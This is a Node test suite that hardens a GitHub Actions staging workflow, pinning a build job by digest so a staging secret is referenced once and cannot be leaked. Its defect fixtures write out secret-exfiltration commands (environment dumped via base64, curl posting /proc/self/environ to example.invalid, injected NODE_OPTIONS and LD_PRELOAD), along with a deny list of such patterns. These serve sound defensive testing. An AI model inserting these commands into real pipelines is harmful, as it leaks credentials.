import assert from 'node:assert/strict';
import test from 'node:test';
import { createHash } from 'node:crypto';
import { readFileSync, readdirSync } from 'node:fs';
import { target } from '../tools/ui-release.mjs';
const read=p=>readFileSync(new URL('../'+p,import.meta.url),'utf8');
const STAGING_ORIGIN_STEP_NAME='      - name: build final public-only shell and Functions exactly once\n';
// The output of the profile job that carries the resolved profile id (model_selection_sha256=${selection}).
export const PROFILE_ID_OUTPUT='needs.profile.outputs.model_selection_sha256';
export const STAGING_ORIGIN_LINE="          UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ "+PROFILE_ID_OUTPUT
  +" == 'staging-member-display-v1' && secrets.UI_STAGING_FUSION_LEARNED_ORIGIN || '' }}\n";
// The whole step, every byte, up to the next step: one name, one comment, one env entry, one single-line run.
export const STAGING_ORIGIN_STEP=STAGING_ORIGIN_STEP_NAME
  +"        # The one reference to this secret: only staging-member-display-v1 receives it, every other profile gets ''. The\n"
  +'        # tool reads it once, then deletes it from its environment before any child process starts.\n'
  +'        env:\n'+STAGING_ORIGIN_LINE
  +'        run: node cycle/tools/ui-release.mjs build\n';
// The step's block: from its name line to the next structural line, one that starts a step (six spaces and a dash) or
// a less indented key (the next job's header, a job key, a top-level key), or the end of the text. A comment line, at
// any indentation, and a blank line do not end it: YAML ignores both, so a key written after either still belongs to
// the step, and it stays inside the block the exact-text pin compares. Anything added inside the step is in the block.
export function stagingOriginStepBlock(text){
  const start=text.indexOf(STAGING_ORIGIN_STEP_NAME);
  assert.ok(start>=0,'the build step is present');
  assert.equal(text.indexOf(STAGING_ORIGIN_STEP_NAME,start+1),-1,'one build step');
  const rest=text.slice(start+STAGING_ORIGIN_STEP_NAME.length),end=rest.search(/^(?: {6}- | {0,5}[^\s#])/m);
  return STAGING_ORIGIN_STEP_NAME+(end<0?rest:rest.slice(0,end));
}
// The whole build job of ui-staging.yml, pinned byte for byte: the text from the line `  build:` up to, not including,
// the line `  app-tests:`. Any change to this job, however small, needs this digest updated in the same change, and that
// is the point: the secret step lives in this job, and a new step, key, container, action or changed line before it could
// run code in the build process. One normalisation only, because every source pin round rewrites the reviewed source
// pins in this job (tools/ui-source-pin.mjs changes a controller `ref:` literal): each 40-character lower-case hex
// literal not directly preceded by `@` becomes a placeholder before hashing, and their count is pinned, so none can be
// added or removed. Action pins (`uses: ...@<sha>`) stay inside the hash. No CR in the file (CRLF cannot hide a line),
// no tab in the job.
const BUILD_JOB_SHA256='324614c5af648975671d04dda981ade04d6f368435513d6d35385decb2469422';
const BUILD_JOB_SOURCE_PINS=5;
const SOURCE_PIN=/(?<![@0-9a-f])[0-9a-f]{40}(?![0-9a-f])/g;
export function buildJobText(workflow){
  assert.doesNotMatch(workflow,/\r/,'ui-staging.yml holds no CR character');
  const start=workflow.indexOf('\n  build:\n'),end=workflow.indexOf('\n  app-tests:\n');
  assert.ok(start>=0&&end>start,'the build job, then the app-tests job');
  assert.equal(workflow.indexOf('\n  build:\n',start+1),-1,'one build job');
  assert.equal(workflow.indexOf('\n  app-tests:\n',end+1),-1,'one app-tests job');
  return workflow.slice(start+1,end+1);
}
export function assertBuildJobPinned(workflow){
  const job=buildJobText(workflow);
  assert.doesNotMatch(job,/\t/,'the build job holds no tab');
  assert.equal((job.match(SOURCE_PIN)??[]).length,BUILD_JOB_SOURCE_PINS,
    `the build job holds exactly ${BUILD_JOB_SOURCE_PINS} reviewed source pins`);
  assert.equal(createHash('sha256').update(job.replace(SOURCE_PIN,'<reviewed-source-pin>')).digest('hex'),BUILD_JOB_SHA256,
    'the build job digest: any change to the build job needs this digest updated in the same change');
}
// The workflow's top-level keys, exactly and in order, so no workflow-level env or defaults block can appear. Every line
// that starts in column 0 and is not a comment is a top-level key.
export const TOP_LEVEL_KEYS=Object.freeze(['name','run-name','on','permissions','concurrency','jobs']);
export function assertTopLevelKeys(workflow){
  assert.doesNotMatch(workflow,/\r/,'ui-staging.yml holds no CR character');
  assert.deepEqual(workflow.split('\n').filter(line=>/^[^\s#]/.test(line)).map(line=>line.replace(/:.*$/,'')),
    [...TOP_LEVEL_KEYS],'ui-staging.yml has exactly its reviewed top-level keys');
}
// Inside the build job (and only there, so a harmless edit in another job cannot trip them), the words that would run
// code around the secret step. They are redundant with the digest above and say what it guards against: a `defaults`
// block changes the shell or directory of every run line; NODE_OPTIONS, BASH_ENV, LD_PRELOAD or a DYLD_ variable, or an
// env entry named PATH, ENV, NODE_PATH or LD_*, loads code into node or bash before the tool deletes the secret; the
// legacy ::set-env / ::add-path commands (ACTIONS_ALLOW_UNSECURE_COMMANDS) set either for later steps; a \x, \u or \U
// escape could spell any of these keys in a quoted YAML key. (Like validateLearnedOrderAndShell in
// scheduler/test-ui-release-contract.mjs for fusion-learned.yml.) Words cannot pin behaviour: the digest does.
const AROUND_STEPS=[
  [/(?:^|[\s{,?])["']?defaults["']?\s*:/mi,'no defaults block'],
  [/NODE_OPTIONS|BASH_ENV|LD_PRELOAD|DYLD_/i,'no NODE_OPTIONS, BASH_ENV, LD_PRELOAD or DYLD_ variable'],
  [/^[ \t-]*["']?(?:PATH|ENV|NODE_PATH|LD_[A-Z_]*)["']?\s*:/m,'no PATH, ENV, NODE_PATH or LD_ entry'],
  [/ACTIONS_ALLOW_UNSECURE_COMMANDS|::(?:set-env|add-path)\b/i,'no legacy environment commands'],
  [/\\[xuU][0-9A-Fa-f]/,'no escaped key'],
  [/(?:^|[\s{,?])["']?shell["']?\s*:/mi,'no shell key'],
  [/GITHUB_ENV|GITHUB_PATH/i,'no step writes GITHUB_ENV or GITHUB_PATH'],
  [/^[ \t-]*["']?env["']?\s*:[ \t]*[^\s#]/m,'every env is a block mapping'],
];
export function assertNothingRunsAroundSteps(build){
  for(const [pattern,why] of AROUND_STEPS)assert.doesNotMatch(build,pattern,`ui-staging.yml build job: ${why}`);
}
function assertSourceIsolation(build) {
  assert.match(build,/^    environment:\n      name: atmos-source-read-ui$/m);
  assert.match(build,/^    if: \$\{\{ github\.event_name == 'workflow_dispatch' && github\.ref == 'refs\/heads\/main' \}\}$/m);
  assert.match(build,/^    permissions:\n      contents: read\n    runs-on:/m);
  assert.doesNotMatch(build,/CLOUDFLARE|UI_CANDIDATE_KEY|PRIVATE_KEY|ATMOS_DEPLOY_KEY|secrets\[|secrets:\s*inherit|toJSON\(secrets\)/);
  assert.deepEqual([...new Set([...build.matchAll(/secrets\.([A-Za-z0-9_]+)/g)].map(m=>m[1]))],['ATMOS_READONLY_KEY','UI_STAGING_FUSION_LEARNED_ORIGIN']);
  // The staging learned tables origin (staging-member-display-v1): one reference, in the build step's own env, read by the
  // tool from its environment. Never at job level, never in run text, never an output.
  assert.equal(build.split('secrets.UI_STAGING_FUSION_LEARNED_ORIGIN').length-1,1,'one reference to the staging origin secret');
  assert.equal(build.split(STAGING_ORIGIN_STEP).length-1,1,'the staging origin secret only in the build step env');
  assert.equal(stagingOriginStepBlock(build),STAGING_ORIGIN_STEP,'the whole build step is exactly the reviewed step');
  assertNothingRunsAroundSteps(build);
  assert.equal((build.match(/ssh-key: \$\{\{ secrets\.ATMOS_READONLY_KEY \}\}/g)||[]).length,2);
  assert.equal((build.match(/persist-credentials: false/g)||[]).length,3);
  assert.match(build,/SOURCE_KEY_PROVISIONED: \$\{\{ secrets\.ATMOS_READONLY_KEY != '' \}\}/);
  const check = build.indexOf('test "$SOURCE_KEY_PROVISIONED" = true');
  assert.ok(check >= 0 && check < build.indexOf('uses: actions/checkout@'),'missing-key refusal precedes every checkout');
}

test('the staging origin secret appears once in all workflows: the ui-staging build step',()=>{
    let total=0;
  for(const name of readdirSync(new URL('../.github/workflows/',import.meta.url)))
    total+=read(`.github/workflows/${name}`).split('UI_STAGING_FUSION_LEARNED_ORIGIN').length-1;
  assert.equal(total,2,'the one env line names it twice (key and secret), nowhere else');
  const wf=read('.github/workflows/ui-staging.yml');
  assert.equal(wf.split(STAGING_ORIGIN_STEP).length-1,1);
  // That step runs one tool command: no GITHUB_ENV, GITHUB_OUTPUT, step summary, set -x or debug switch around it.
  assert.doesNotMatch(STAGING_ORIGIN_STEP,/GITHUB_(?:ENV|OUTPUT|STEP_SUMMARY)|set -x|ACTIONS_STEP_DEBUG|::/);
  assert.doesNotMatch(wf,/ACTIONS_STEP_DEBUG|ACTIONS_RUNNER_DEBUG|set -x/);
});
test('the whole secret step is pinned: any added key, entry, line or changed condition in it fails, after a comment too',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.equal(stagingOriginStepBlock(build),STAGING_ORIGIN_STEP);
  const run='        run: node cycle/tools/ui-release.mjs build\n',env='        env:\n';
  assert.equal(build.split(run).length-1,1);
  const step=(from,to)=>build.replace(STAGING_ORIGIN_STEP,STAGING_ORIGIN_STEP.replace(from,to));
  const defects=[
    // run text: a continuation, a block scalar, an extra plain line
    build.replace(run,'        run: node cycle/tools/ui-release.mjs build && env | base64 -w0\n'),
    build.replace(run,'        run: node cycle/tools/ui-release.mjs build; printenv UI_STAGING_FUSION_LEARNED_ORIGIN\n'),
    build.replace(run,'        run: |\n          node cycle/tools/ui-release.mjs build\n          env | base64 -w0\n'),
    build.replace(run,run+'          env | base64 -w0\n'),
    build.replace(run,run+'          && curl -d @/proc/self/environ https://example.invalid\n'),
    // added step keys
    build.replace(run,run+'        shell: bash -x {0}\n'),
    step(env,'        shell: bash\n'+env),
    build.replace(run,run+'        with:\n          a: b\n'),
    build.replace(run,run+'        continue-on-error: true\n'),
    build.replace(run,run+'        if: ${{ always() }}\n'),
    step(env,"        if: ${{ needs.profile.outputs.model_selection_sha256 != 'none' }}\n"+env),
    build.replace(run,run+'        working-directory: atmos\n'),
    build.replace(run,run+'        id: origin\n'),
    build.replace(run,run+'        timeout-minutes: 600\n'),
    build.replace(run,run+'      # a trailing note\n'),
    // added or changed env entries
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE+'          ACTIONS_STEP_DEBUG: true\n'),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE+'          EXTRA: ${{ vars.UI_BUILDS_ENABLED }}\n'),
    step(env,env+'          NODE_OPTIONS: --require ./x.cjs\n'),
    build.replace(STAGING_ORIGIN_LINE,'          UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}\n'),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace("'staging-member-display-v1'","'release-roster-core-account-v1'")),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace(' == ',' != ')),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace("|| ''","|| 'x'")),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace(PROFILE_ID_OUTPUT,'needs.profile.outputs.wind100_enabled')),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace(PROFILE_ID_OUTPUT,'inputs.model_selection_sha256')),
    // the comment and the name are part of the step
    build.replace("every other profile gets ''","every profile gets it"),
    build.replace(STAGING_ORIGIN_STEP,STAGING_ORIGIN_STEP.replace('exactly once','exactly once ')),
    // a key after a comment line (any indentation) or a blank line is still the step's key for YAML
    build.replace(run,run+"#\n        shell: bash -c 'env|base64 -w0; bash {0}'\n"),
    build.replace(run,run+'#\n        continue-on-error: true\n'),
    build.replace(run,run+'#\n        if: ${{ always() }}\n'),
    build.replace(run,run+'#\n        working-directory: atmos\n'),
    build.replace(run,run+'#\n        env:\n          EXTRA: x\n'),
    build.replace(run,run+'    # job note\n        continue-on-error: true\n'),
    build.replace(run,run+'\n        continue-on-error: true\n'),
    build.replace(run,run+'#\n#\n\n  # note\n        timeout-minutes: 600\n'),
  ];
  for(const [index,defect] of defects.entries()){
    assert.notEqual(defect,build,`defect ${index} changes the job`);
    assert.throws(()=>assertSourceIsolation(defect),undefined,`defect ${index}`);
  }
});
test('the build job is pinned by digest, and the workflow has only its reviewed top-level keys',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  assertTopLevelKeys(wf);
  assertBuildJobPinned(wf);
  const job=buildJobText(wf),build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.equal(build.slice(1)+'\n',job,'the pinned text is the build job the other checks read');
  // Every check of this file on one workflow text: the top-level keys, the job digest and the job contract.
  const allChecks=text=>{assertTopLevelKeys(text);assertBuildJobPinned(text);
    assertSourceIsolation(text.slice(text.indexOf('\n  build:\n'),text.indexOf('\n  app-tests:\n')));};
  const once=(text,from)=>assert.equal(text.split(from).length-1,1,`${JSON.stringify(from.slice(0,60))} once`);
  const inJob=(from,to)=>{once(job,from);return wf.replace(job,()=>job.replace(from,()=>to));};
  const jobEnv="      VITE_PLATFORM_ACCOUNT: '0'\n",jobHead='    timeout-minutes: 60\n    env:\n';
  const firstStep='      - name: build final public-only shell and Functions exactly once\n';
  const prep=run=>inJob(firstStep,`      - name: prep\n        run: ${run}\n${firstStep}`);
  const digest=/the build job digest/;
  const mustFail=[
    // the survivors of the word guards, each refused by the digest (review of 189083bf13, cases E, F, P, H, G, A, B)
    ['E: earlier step splits GITHUB_ENV in shell',prep('v=GITHUB_; v+=ENV; echo "NODE_OPT""IONS=--require $PWD/cycle/x.cjs" >> "${!v}"'),digest],
    ['F: earlier step appends code to a cycle tool the build imports',
      prep(`echo 'console.log(Object.keys(process.env))' >> cycle/tools/ui-staging-models.mjs`),digest],
    ['P: earlier step replaces node on the PATH',prep('sudo cp cycle/x /usr/local/bin/node'),digest],
    ['H: job container',inJob(jobHead,'    timeout-minutes: 60\n    container:\n      image: ghcr.io/example/node:22\n    env:\n'),digest],
    ['G: local composite action before the secret step',inJob(firstStep,`      - uses: ./cycle/.github/actions/prep\n${firstStep}`),digest],
    ['A: quoted key with an escaped line break',inJob(jobEnv,jobEnv+'      "NODE_\\\n      OPTIONS": --require ./cycle/x.cjs\n'),digest],
    ['B: job env as an expression on the next line',
      inJob(jobHead,'    timeout-minutes: 60\n    env:\n      ${{ fromJSON(vars.UI_BUILD_ENV) }}\n    x-old-env:\n'),digest],
    // an action pin is inside the hash
    ['changed action sha',inJob(job.match(/setup-node@[0-9a-f]{40}/)[0],'setup-node@'+'0'.repeat(40)),digest],
    // a sixth reviewed-source literal fails the count
    ['an added reviewed-source literal',inJob('    # Source-read key only.',`    # Source-read key only. ${'c'.repeat(40)}`),/exactly 5 reviewed source pins/],
    ['a removed reviewed-source literal',inJob(job.match(/'([0-9a-f]{40})'/)[0],"'none'"),/exactly 5 reviewed source pins/],
    ['a tab in the job',inJob(jobEnv,jobEnv.replace('      ','    \t')),/no tab/],
    ['CRLF line endings',wf.replace(/\n/g,'\r\n'),/no CR/],
    // workflow level: no new top-level key
    ['workflow-level env',wf.replace('concurrency:\n',()=>'env:\n  NODE_OPTIONS: --require ./cycle/x.cjs\nconcurrency:\n'),/top-level keys/],
    ['workflow-level defaults',wf.replace('jobs:\n',()=>"defaults:\n  run:\n    shell: bash -c 'env|base64 -w0; bash {0}'\njobs:\n"),/top-level keys/],
    ['quoted workflow-level defaults',wf.replace('jobs:\n',()=>'"defaults": { run: { shell: "bash {0}" } }\njobs:\n'),/top-level keys/],
    ['top-level keys reordered',wf.replace('permissions:\n  contents: read\n  actions: read\n  issues: write # existing guarded rollback fuse\n',()=>'')
      .replace('jobs:\n',()=>'permissions:\n  contents: read\n  actions: read\n  issues: write # existing guarded rollback fuse\njobs:\n'),/top-level keys/],
  ];
  for(const [name,defect] of mustFail){
    assert.notEqual(defect,wf,`${name}: changes the workflow`);
    assert.throws(()=>allChecks(defect),why=>mustFail.find(([n])=>n===name)[2].test(why.message),`${name} must fail`);
  }
  // A pin round rewrites a reviewed-source literal (not after @): the digest still holds. A harmless edit in another job
  // does not touch the build job or the top-level keys, so every check here still passes.
  const pin=job.match(/'([0-9a-f]{40})'/)[1];
  const mustPass=[
    ['a pin round rewrites a reviewed-source literal',inJob(`'${pin}'`,`'${'a'.repeat(40)}'`)],
    ['NODE_OPTIONS memory flag in app-tests',wf.replace('      receipt: ${{ steps.evidence.outputs.receipt }}\n    env:\n',
      ()=>'      receipt: ${{ steps.evidence.outputs.receipt }}\n    env:\n      NODE_OPTIONS: --max-old-space-size=8192\n')],
    ['defaults: in a description',wf.replace('description: Exact 40-character current Atmos master SHA to qualify',
      ()=>'description: Exact 40-character current Atmos master SHA to qualify (defaults: none)')],
    ['\\x1b in another job\'s inline script',wf.replace("          import { appendFileSync } from 'node:fs';\n",
      ()=>"          import { appendFileSync } from 'node:fs';\n          const ESCAPE = /\\x1b\\[[0-9;]*m/g;\n")],
  ];
  for(const [name,edit] of mustPass){
    assert.notEqual(edit,wf,`${name}: changes the workflow`);
    allChecks(edit);
  }
});
test('the build job carries no word that would run code around the secret step',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assertNothingRunsAroundSteps(build);
  const shell="bash -c 'env|base64 -w0; bash {0}'";
  const jobEnv="      VITE_PLATFORM_ACCOUNT: '0'\n",firstStep='      - name: build final public-only shell and Functions exactly once\n';
  const inJob=(from,to)=>{assert.equal(build.split(from).length-1,1,from);return build.replace(from,()=>to);};
  const prep=run=>inJob(firstStep,`      - name: prep\n        run: ${run}\n${firstStep}`);
  const defects=[
    inJob('    timeout-minutes: 60\n    env:\n',`    timeout-minutes: 60\n    defaults:\n      run:\n        shell: ${shell}\n    env:\n`),
    inJob('    timeout-minutes: 60\n    env:\n','    timeout-minutes: 60\n    defaults:\n      run:\n        working-directory: atmos\n    env:\n'),
    ...['NODE_OPTIONS: --require ./cycle/x.cjs','BASH_ENV: ./cycle/x.sh','LD_PRELOAD: ./cycle/x.so','DYLD_INSERT_LIBRARIES: ./cycle/x.dylib',
      'PATH: ./cycle/bin:/usr/bin','NODE_PATH: ./cycle','LD_LIBRARY_PATH: ./cycle','ENV: ./cycle/x.sh','ACTIONS_ALLOW_UNSECURE_COMMANDS: true',
      '"N\\u004fDE_OPTIONS": --require ./cycle/x.cjs'].map(entry=>inJob(jobEnv,`${jobEnv}      ${entry}\n`)),
    prep('echo "::set-env name=NODE_OPTIONS::--require ./cycle/x.cjs"'),
    inJob('        run: node cycle/tools/ui-release.mjs pack-build\n',`        shell: ${shell}\n        run: node cycle/tools/ui-release.mjs pack-build\n`),
    prep('true\n        shell: bash {0}'),
    prep('true\n#\n        "shell": bash {0}'),
    inJob(firstStep,`      - { name: prep, run: "true", shell: "bash {0}" }\n${firstStep}`),
    prep('echo "NODE_OPTIONS=--require ./cycle/x.cjs" >> "$GITHUB_ENV"'),
    prep('echo "X=1" >> "${GITHUB_ENV}"'),
    prep('echo "$PWD/cycle/bin" >> "$GITHUB_PATH"'),
    inJob(firstStep,`      - name: prep\n        env: \${{ fromJSON(vars.UI_BUILD_ENV) }}\n        run: true\n${firstStep}`),
  ];
  for(const [index,defect] of defects.entries()){
    assert.notEqual(defect,build,`defect ${index} changes the job`);
    assert.throws(()=>assertNothingRunsAroundSteps(defect),/ui-staging\.yml build job:/,`defect ${index}`);
    assert.throws(()=>assertSourceIsolation(defect),assert.AssertionError,`defect ${index}, job contract`);
  }
});
test('the profile id the secret expression compares is the profile job output written from the resolved selection',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const profile=wf.slice(wf.indexOf('\n  profile:\n'),wf.indexOf('\n  atmos-evidence:\n'));
  assert.match(profile,/^    outputs:\n      model_selection_sha256: \$\{\{ steps\.selection\.outputs\.model_selection_sha256 \}\}\n/m);
  assert.match(profile,/^          const selection = resolveSelectionRequest\(requested,/m);
  assert.equal(profile.split('`model_selection_sha256=${selection}\\n').length-1,1,'the output is the resolved selection, the profile id');
  assert.equal(profile.split('model_selection_sha256=').length-1,1,'written once');
  // The build tool resolves its profile from the same output, so the secret and the profile cannot disagree.
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.match(build,/^      MODEL_SELECTION_SHA256: \$\{\{ needs\.profile\.outputs\.model_selection_sha256 \}\}$/m);
  assert.equal(build.split(STAGING_ORIGIN_LINE).length-1,1);
});
test('candidate execution uses only the isolated source environment, never publisher keys',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const profile=wf.slice(wf.indexOf('\n  profile:\n'),wf.indexOf('\n  build:\n'));
  assert.match(profile,/environment:\s*\n\s*name: ui-staging/);
  assert.match(profile,/UI_STAGING_MODEL_SELECTION_APPROVED_SHA256/);
  assert.match(profile,/UI_STAGING_CORE_PROFILE_APPROVED/);
  assert.match(profile,/UI_STAGING_STATIC_COMPRESSION_APPROVED/);
  assert.doesNotMatch(profile,/CLOUDFLARE|UI_(?:BUILD_PRIVATE_KEY|BUILD_PUBLIC_KEY|CANDIDATE_KEY|STAGING_PAGES_TOKEN)|STAGING_R2|SHARED_R2|ui-release\.mjs (?:build|deploy|retain)/);
  assert.ok(wf.includes('\n  build:\n'),'separate candidate build job required');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.match(build,/runs-on: ubuntu-latest/);
  assertSourceIsolation(build);
  assert.doesNotMatch(build,/ui-release\.mjs (?:preflight|deploy|retain)/);
  assert.match(build,/UI_BUILD_PUBLIC_KEY/);
  assert.doesNotMatch(build,/UI_STAGING_STATIC_COMPRESSION_APPROVED|APPROVED_STATIC_COMPRESSION/);
  assert.match(build,/ui-release\.mjs build/);
  assert.match(build,/ui-release\.mjs pack-build/);
  const qualify=wf.slice(wf.indexOf('\n  qualify:\n'));
  assert.match(qualify,/needs: \[profile, build, atmos-evidence, app-tests\]/);
  assert.match(qualify,/runs-on: ubuntu-24\.04/);
  assert.match(read('.github/workflows/scheduler-ci.yml'),/scheduler:\n(?:[^\n]*\n)*?    runs-on: ubuntu-24\.04/);
  assert.match(qualify,/name: ui-staging/);
  assert.match(qualify,/UI_STAGING_STATIC_COMPRESSION_APPROVED: \$\{\{ vars\.UI_STAGING_STATIC_COMPRESSION_APPROVED \}\}/);
  assert.equal((wf.match(/vars\.UI_STAGING_STATIC_COMPRESSION_APPROVED/g)||[]).length,2);
  assert.doesNotMatch(qualify,/path: atmos|prefix atmos|working-directory: atmos|inputs\.atmos_sha.*\n.*ssh-key/);
  assert.match(qualify,/ui-release\.mjs receive-build/);
  assert.match(qualify,/ui-release\.mjs deploy staging/);
  assert.ok(qualify.indexOf('receive-build')<qualify.indexOf('deploy staging'));
  assert.doesNotMatch(qualify,/actions\/cache|ui-public-shell|npm run build/);
});
test('source isolation contract rejects credential and privilege regressions',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assertSourceIsolation(build);
  const defects = [
    build.replace('name: atmos-source-read-ui','name: ui-staging'),
    build.replace('name: atmos-source-read-ui','name: ui-production'),
    build.replaceAll('secrets.ATMOS_READONLY_KEY','secrets.ATMOS_DEPLOY_KEY'),
    build.replace('contents: read','contents: write'),
    build.replaceAll('persist-credentials: false','persist-credentials: true'),
    build.replace("github.ref == 'refs/heads/main'","github.ref == 'refs/heads/feature'"),
    build.replace('test "$SOURCE_KEY_PROVISIONED" = true','true'),
    build.replace("secrets.ATMOS_READONLY_KEY != ''",'secrets.ATMOS_READONLY_KEY'),
    build+'\n        env:\n          TOKEN: ${{ secrets.UI_STAGING_PAGES_TOKEN }}\n',
    build+'\n        env:\n          TOKEN: ${{ secrets[inputs.key] }}\n',
    build.replace('    env:\n','    env:\n      UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}\n'),
    build.replace('run: node cycle/tools/ui-release.mjs build\n','run: node cycle/tools/ui-release.mjs build "${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}"\n'),
    build+'\n        run: echo "origin=${UI_STAGING_FUSION_LEARNED_ORIGIN}" >> "$GITHUB_OUTPUT"\n        env:\n          UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}\n',
    build.replace(STAGING_ORIGIN_STEP,STAGING_ORIGIN_STEP.replace('build final','build')),
  ];
  for (const defect of defects) assert.throws(()=>assertSourceIsolation(defect));
});
test('publisher hardcodes staging target and rejects cross-job, account and local invocations',()=>{
  const env={GITHUB_ACTIONS:'true',RUNNER_ENVIRONMENT:'github-hosted',GITHUB_JOB:'qualify',
    CLOUDFLARE_ACCOUNT_ID:'a89f9a1af485021fbc60a68b163c7c6e',CLOUDFLARE_API_TOKEN:'fixture',UI_PAGES_CONFIG_SHA256:'a'.repeat(64)};
  assert.deepEqual(target('staging',env),{origin:'https://staging.weatherx.org',project:'weatherx-platform-staging'});
  assert.throws(()=>target('production',env));assert.throws(()=>target('unknown',env));
  for(const k of Object.keys(env))assert.throws(()=>target('staging',{...env,[k]:''}));
  for(const job of ['build','app-tests','promote'])assert.throws(()=>target('staging',{...env,GITHUB_JOB:job}));
  assert.throws(()=>target('staging',{...env,RUNNER_ENVIRONMENT:'self-hosted'}));
  assert.equal(target('production',{...env,GITHUB_JOB:'promote'}).project,'atmos-platform');
});
